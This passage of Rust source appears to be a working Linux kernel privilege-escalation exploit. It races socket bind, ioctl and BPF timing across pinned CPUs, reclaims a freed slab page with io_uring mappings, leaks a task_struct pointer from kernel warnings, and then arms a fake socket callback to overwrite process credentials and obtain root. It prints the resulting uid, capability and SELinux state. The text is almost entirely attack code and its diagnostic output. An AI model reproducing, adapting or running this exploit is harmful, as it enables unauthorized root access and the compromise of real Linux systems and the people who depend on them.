            batch[idx] = -1;
            if fd < 0 {
                t += 1;
                continue;
            }
            attempts_done += 1;
            let d_eff_ns = if adapt != 0 {
                if d_hist.is_empty() { d_ns } else { median_i64(&d_hist) }
            } else {
                d_ns
            };
            if warm & 1 != 0 {
                let one: u32 = 1;
                let wr = unsafe { setsockopt(fd, SOL_SOCKET, 9, &one as *const u32 as *const c_void, 4) };
                if attempts_done <= 2 {
                    println!("WARM1 att={} fd={} wr={} errno={}", att, fd, wr, if wr < 0 { errno() } else { 0 });
                }
            }

            // Phase 1: bind on CPU1, ioctl on CPUs 2..5.
            let now = rd_cycles() as i64;
            let tbase = now + ns_to_cyc(lead1_ns);
            sh.fd.store(fd, Ordering::Relaxed);
            sh.targets[1].store(tbase, Ordering::Relaxed);
            for k in 0..4usize {
                sh.targets[2 + k].store(tbase + ns_to_cyc(d_eff_ns + (k as i64) * stagger_ns), Ordering::Relaxed);
            }
            sh.done1.store(0, Ordering::Relaxed);
            sh.epoch.fetch_add(1, Ordering::Release);
            if warm & 2 != 0 {
                let one: u32 = 1;
                let wr = unsafe { setsockopt(fd, SOL_SOCKET, 9, &one as *const u32 as *const c_void, 4) };
                if attempts_done <= 2 {
                    println!("WARM2 att={} fd={} wr={} errno={}", att, fd, wr, if wr < 0 { errno() } else { 0 });
                }
            }
            if !wait_phase1(&sh, tbase + ns_to_cyc(1_000_000)) {
                let d1 = sh.done1.load(Ordering::Acquire);
                println!("TIMEOUT phase1 att={} t={} done1={:#x} now-tbase_ns={}", att, t, d1,
                    cyc_to_ns((rd_cycles() as i64 - tbase).unsigned_abs()));
                for cpu in 1..=5 {
                    if d1 & (1u32 << cpu) == 0 {
                        let ent = sh.enter[cpu].load(Ordering::Relaxed);
                        let ext = sh.exit[cpu].load(Ordering::Relaxed);
                        println!("  MISS cpu={} state={} ent_rel_ns={} ext_rel_ns={} res={} err={}",
                            cpu, sh.state[cpu].load(Ordering::Relaxed),
                            if ent != 0 { cyc_to_ns((ent - sh.targets[cpu].load(Ordering::Relaxed)).unsigned_abs()) as i64 } else { -1 },
                            if ext != 0 { cyc_to_ns((ext - sh.targets[cpu].load(Ordering::Relaxed)).unsigned_abs()) as i64 } else { -1 },
                            sh.res[cpu].load(Ordering::Relaxed), sh.err[cpu].load(Ordering::Relaxed));
                    }
                }
                unsafe { close(fd); }
                t += 1;
                continue;
            }
            if adapt != 0 {
                let l1_a = rel_ns(sh.enter[1].load(Ordering::Relaxed), sh.targets[1].load(Ordering::Relaxed));
                let bdur_a = cyc_to_ns(sh.exit[1].load(Ordering::Relaxed).saturating_sub(sh.enter[1].load(Ordering::Relaxed)) as u64) as i64;
                if l1_a >= 0 && l1_a <= 2000 && bdur_a > 100 && bdur_a <= 60000 {
                    let mut cands: Vec<i64> = Vec::new();
                    for k in 0..4usize {
                        let cpu = 2 + k;
                        let lk = rel_ns(sh.enter[cpu].load(Ordering::Relaxed), sh.targets[cpu].load(Ordering::Relaxed));
                        if lk < 0 || lk > 2000 { continue; }
                        let idur = cyc_to_ns(sh.exit[cpu].load(Ordering::Relaxed).saturating_sub(sh.enter[cpu].load(Ordering::Relaxed)) as u64) as i64;
                        if idur <= 100 || idur > 60000 { continue; }
                        cands.push(bdur_a - idur + l1_a - lk - (k as i64) * stagger_ns);
                    }
                    if !cands.is_empty() {
                        cands.sort_unstable();
                        let sample = cands[cands.len() / 2];
                        d_hist.push(sample);
                        if d_hist.len() > adapt_win.max(1) {
                            d_hist.remove(0);
                        }
                    }
                }
            }
            let r_bind = sh.res[1].load(Ordering::Relaxed);
            let e_bind = sh.err[1].load(Ordering::Relaxed);
            if r_bind != 0 {
                bind_errs += 1;
                if bind_errs <= 5 {
                    println!("bind_err att={} t={} errno={} r_bind={}", att, t, e_bind, r_bind);
                }
                unsafe { close(fd); }
                t += 1;
                continue;
            }
            let t_attach0 = rd_cycles();
            if let Err(e) = attach_nlattr(fd, calls) {
                attach_errs += 1;
                println!("ABORT attach failed att={} t={} calls={} errno={} {:?}", att, t, calls, e.raw_os_error().unwrap_or(0), e);
                unsafe { close(fd); }
                break 'rounds;
            }
            let t_attach1 = rd_cycles();
            let attach_ns = cyc_to_ns(t_attach1 - t_attach0);

            // Phase 2: sender CPU5 sends to PORT; close A during the BPF stall, then
            // immediately reclaim A's freed order-3 slab page with a fresh io_uring.
            let want_marker = marker_for(att as u64);
            sh.send_marker.store(want_marker, Ordering::Relaxed);
            let now2 = rd_cycles() as i64;
            let send_target = now2 + ns_to_cyc(lead2_ns);
            let close_target = send_target + ns_to_cyc(tclose_ns);
            sh.send_port.store(PORT, Ordering::Relaxed);
            sh.send_target.store(send_target, Ordering::Relaxed);
            sh.done2.store(0, Ordering::Relaxed);
            sh.send_epoch.fetch_add(1, Ordering::Release);
            spin_until(close_target);

            let close_t0 = rd_cycles();
            unsafe { close(fd); }
            let close_t1 = rd_cycles();

            let setup_t0 = rd_cycles();
            let (ufd, _params) = setup_uring(512);
            let setup_t1 = rd_cycles();
            let mut rings: *mut u8 = std::ptr::null_mut();
            let mut sqes: *mut u8 = std::ptr::null_mut();
            let mut mmap_t1 = setup_t1;
            if ufd >= 0 {
                rings = make_map(ufd, IORING_OFF_SQ_RING, MAP_LEN);
                if !rings.is_null() {
                    fill_slots(rings, MAP_LEN, &tmpl);
                }
                sqes = make_map(ufd, IORING_OFF_SQES, MAP_LEN);
                if !sqes.is_null() {
                    fill_slots(sqes, MAP_LEN, &tmpl);
                }
                mmap_t1 = rd_cycles();
            }
            let fill_t1 = rd_cycles();

            let p2ok = wait_phase2(&sh, rd_cycles() as i64 + ns_to_cyc(10_000_000));
            if p2ok {
                spin_until((rd_cycles() as i64) + ns_to_cyc(extra_ns));
            }
            let send_ns = {
                let se = sh.send_exit.load(Ordering::Relaxed);
                let ss = sh.send_enter.load(Ordering::Relaxed);
                if se > ss { cyc_to_ns((se - ss) as u64) } else { 0 }
            };
            let send_rs = sh.res_send.load(Ordering::Relaxed);

            let mut mismatches: Vec<Mismatch> = Vec::new();
            if ufd >= 0 && !rings.is_null() && !sqes.is_null() {
                std::sync::atomic::fence(std::sync::atomic::Ordering::SeqCst);
                scan_map(rings, &tmpl, 0, &mut mismatches);
                scan_map(sqes, &tmpl, 1, &mut mismatches);
                if mismatches.is_empty() {
                    unsafe { munmap(rings as *mut c_void, MAP_LEN); munmap(sqes as *mut c_void, MAP_LEN); close(ufd); }
                } else {
                    held.push((ufd, rings, sqes));
                }
            } else {
                uring_errs += 1;
            }

            let reclaim_ns = cyc_to_ns(fill_t1 - close_t0);
            let close_ns = cyc_to_ns(close_t1 - close_t0);
            let setup_ns = if ufd >= 0 { cyc_to_ns(setup_t1 - setup_t0) } else { 0 };
            let mmap_ns = if ufd >= 0 { cyc_to_ns(mmap_t1 - setup_t1) } else { 0 };
            let fill_ns = if ufd >= 0 && !rings.is_null() && !sqes.is_null() { cyc_to_ns(fill_t1 - mmap_t1) } else { 0 };
            let enforce_now = read_enforce();

            let l1 = rel_ns(sh.enter[1].load(Ordering::Relaxed), sh.targets[1].load(Ordering::Relaxed));
            let l2 = rel_ns(sh.enter[2].load(Ordering::Relaxed), sh.targets[2].load(Ordering::Relaxed));
            let l3 = rel_ns(sh.enter[3].load(Ordering::Relaxed), sh.targets[3].load(Ordering::Relaxed));
            let l4 = rel_ns(sh.enter[4].load(Ordering::Relaxed), sh.targets[4].load(Ordering::Relaxed));
            let l5 = rel_ns(sh.enter[5].load(Ordering::Relaxed), sh.targets[5].load(Ordering::Relaxed));
            println!("ATT att={} t={} bind_ok=1 bind_ns={} attach_us={} close_ns={} setup_ns={} mmap_ns={} fill_ns={} reclaim_us={} send_us={} send_rs={} p2ok={} ufd={} mism={} enforce={} l=[{},{},{},{},{}] d_eff={}",
                att, t,
                cyc_to_ns(sh.exit[1].load(Ordering::Relaxed).saturating_sub(sh.enter[1].load(Ordering::Relaxed)) as u64),
                attach_ns / 1000, close_ns, setup_ns, mmap_ns, fill_ns, reclaim_ns / 1000,
                send_ns / 1000, send_rs, p2ok, ufd, mismatches.len(), enforce_now, l1, l2, l3, l4, l5, d_eff_ns);

            if !mismatches.is_empty() {
                total_mismatch_attempts += 1;
                for m in mismatches.iter().take(40) {
                    let slot = m.off / OBJ_SIZE;
                    let field = m.off % OBJ_SIZE;
                    println!("MISMATCH map={} off={:#x} slot={} field={:#x} got={:#x} exp={:#x}",
                        if m.map_id == 0 { "rings" } else { "sqes" }, m.off, slot, field, m.got, m.exp);
                }
                if stage == 1 {
                    let pid = std::process::id();
                    let mut tid = sh.worker_tid.load(Ordering::Acquire);
                    for _ in 0..1000 {
                        if tid != 0 { break; }
                        thread::sleep(std::time::Duration::from_millis(1));
                        tid = sh.worker_tid.load(Ordering::Acquire);
                    }
                    println!("STAGE1_HIT att={} t={} enforce={} mism={} pid={} worker_tid={} elapsed_ms={}", att, t, enforce_now, mismatches.len(), pid, tid, elapsed_ms(start_cyc));
                    let mut parsed: Option<(u64, u64, u64)> = None;
                    let mut parse_err: i32 = 0;
                    let parse_start = rd_cycles();
                    let mut parse_tries = 0u32;
                    for _try in 0..100 {
                        parse_tries += 1;
                        match parse_warn_for_pid(tid) {
                            Ok(Some(v)) => { parsed = Some(v); break; }
                            Ok(None) => {}
                            Err(e) => { parse_err = e; }
                        }
                        thread::sleep(std::time::Duration::from_millis(20));
                    }
                    println!("STAGE1_PARSE pid={} worker_tid={} tries={} parse_us={} found={} elapsed_ms={}", pid, tid, parse_tries, cyc_to_ns(rd_cycles().saturating_sub(parse_start)) / 1000, parsed.is_some(), elapsed_ms(start_cyc));
                    match parsed {
                        Some((x21, x22, x19)) if x21 == x22 && valid_task_ptr(x21) => {
                            task_ptr = x21;
                            stage = 2;
                            sh.stage2_armed.store(true, Ordering::Release);
                            println!("STAGE1_LEAK pid={} worker_tid={} task={:#x} x22={:#x} fake_sk={:#x} valid=1 raw_err={} real_cred_target={:#x} cred_target={:#x} elapsed_ms={}",
                                pid, tid, x21, x22, x19, parse_err, task_ptr + TASK_REAL_CRED_OFF, task_ptr + TASK_CRED_OFF, elapsed_ms(start_cyc));
                            println!("STAGE2_ARMED att={} next_t={} callback={:#x} real_cred_target={:#x} cred_target={:#x} elapsed_ms={}",
                                att, t + 1, CFI_UDP_LIB_UNHASH, task_ptr + TASK_REAL_CRED_OFF, task_ptr + TASK_CRED_OFF, elapsed_ms(start_cyc));
                            t += 1;
                            continue;
                        }
                        Some((x21, x22, x19)) => {
                            println!("STAGE1_LEAK_INVALID pid={} worker_tid={} x21={:#x} x22={:#x} x19={:#x} valid={} raw_err={}",
                                pid, tid, x21, x22, x19, valid_task_ptr(x21), parse_err);
                            break 'rounds;
                        }
                        None => {
                            println!("STAGE1_LEAK_MISSING pid={} worker_tid={} raw_err={}", pid, tid, parse_err);
                            break 'rounds;
                        }
                    }
                } else {
                    println!("STAGE2_HIT att={} t={} enforce={} mism={} root_flag={} root_done={} elapsed_ms={}",
                        att, t, enforce_now, mismatches.len(),
                        sh.root_flag.load(Ordering::Acquire), sh.root_done.load(Ordering::Acquire), elapsed_ms(start_cyc));
                    let deadline = rd_cycles() as i64 + ns_to_cyc(300_000_000);
                    while !sh.root_done.load(Ordering::Acquire) && (rd_cycles() as i64) < deadline {
                        thread::sleep(std::time::Duration::from_millis(1));
                    }
                    println!("ROOT_RESULT att={} t={} root_flag={} root_done={} root_tid={} uid_before={} euid_before={} gid_before={} egid_before={} setresgid_ret={} setresgid_errno={} setresuid_ret={} setresuid_errno={} uid_after={} euid_after={} gid_after={} egid_after={} enforce={} elapsed_ms={}",
                        att, t,
                        sh.root_flag.load(Ordering::Acquire), sh.root_done.load(Ordering::Acquire),
                        sh.root_tid.load(Ordering::Relaxed),
                        sh.root_uid_before.load(Ordering::Relaxed), sh.root_euid_before.load(Ordering::Relaxed),
                        sh.root_gid_before.load(Ordering::Relaxed), sh.root_egid_before.load(Ordering::Relaxed),
                        sh.root_setres_rg.load(Ordering::Relaxed), sh.root_setres_errg.load(Ordering::Relaxed),
                        sh.root_setres_ru.load(Ordering::Relaxed), sh.root_setres_erru.load(Ordering::Relaxed),
                        sh.root_uid_after.load(Ordering::Relaxed), sh.root_euid_after.load(Ordering::Relaxed),
                        sh.root_gid_after.load(Ordering::Relaxed), sh.root_egid_after.load(Ordering::Relaxed),
                        read_enforce(), elapsed_ms(start_cyc));
                    let rtid = sh.root_tid.load(Ordering::Relaxed);
                    let status_path = format!("/proc/self/task/{}/status", rtid);
                    match std::fs::read_to_string(&status_path) {
                        Ok(stext) => {
                            let mut printed = 0usize;
                            for line in stext.lines() {
                                if line.starts_with("Name:")
                                    || line.starts_with("Uid:")
                                    || line.starts_with("Gid:")
                                    || line.starts_with("CapInh:")
                                    || line.starts_with("CapPrm:")
                                    || line.starts_with("CapEff:")
                                    || line.starts_with("CapBnd:")
                                    || line.starts_with("CapAmb:")
                                    || line.starts_with("NoNewPrivs:")
                                    || line.starts_with("Seccomp:")
                                {
                                    println!("ROOT_THREAD_STATUS {}", line);
                                    printed += 1;
                                }
                            }
                            println!("ROOT_THREAD_STATUS_READ path={} bytes={} printed={}", status_path, stext.len(), printed);
                        }
                        Err(e) => {
                            println!("ROOT_THREAD_STATUS_READ_ERR path={} errno={} err={:?}", status_path, e.raw_os_error().unwrap_or(0), e);
                        }
                    }
                    let ctx_path = format!("/proc/self/task/{}/attr/current", rtid);
                    match std::fs::read_to_string(&ctx_path) {
                        Ok(ctext) => {
                            println!("ROOT_THREAD_CONTEXT path={} value={}", ctx_path, ctext.trim_end_matches(|c: char| c == '\0' || c == '\n' || c == '\r'));
                        }
                        Err(e) => {
                            println!("ROOT_THREAD_CONTEXT_ERR path={} errno={} err={:?}", ctx_path, e.raw_os_error().unwrap_or(0), e);
                        }
                    }
                    break 'rounds;
                }
            }

            t += 1;
        }

        // Close kept sockets not consumed in this round before any re-groom.
        for i in 0..n {
            if i % SLAB_OBJS == 0 && batch[i] >= 0 {
                unsafe { close(batch[i]); }
                batch[i] = -1;
            }
        }
        println!("ROUND_DONE round={} round_att={} attempts_done={} att_global={} elapsed_ms={}",
            round, round_att, attempts_done, att_global, elapsed_ms(start_cyc));
    }

    println!("RECLAIM done attempts={} total_mismatch_attempts={} bind_errs={} attach_errs={} uring_errs={} held={} enforce_after={} now_ns={} elapsed_ms={} rounds_done={}",
        attempts_done, total_mismatch_attempts, bind_errs, attach_errs, uring_errs, held.len(), read_enforce(), now_ns(), elapsed_ms(start_cyc), rounds_done);

    sh.stop.store(true, Ordering::Relaxed);
    sh.epoch.fetch_add(1, Ordering::Release);
    for h in handles {
        let _ = h.join();
    }
    unsafe {
        if keep >= 0 { close(keep); }
        close(send_sock);
    }
    let _ = mem::size_of::<CqOffsets>();
}
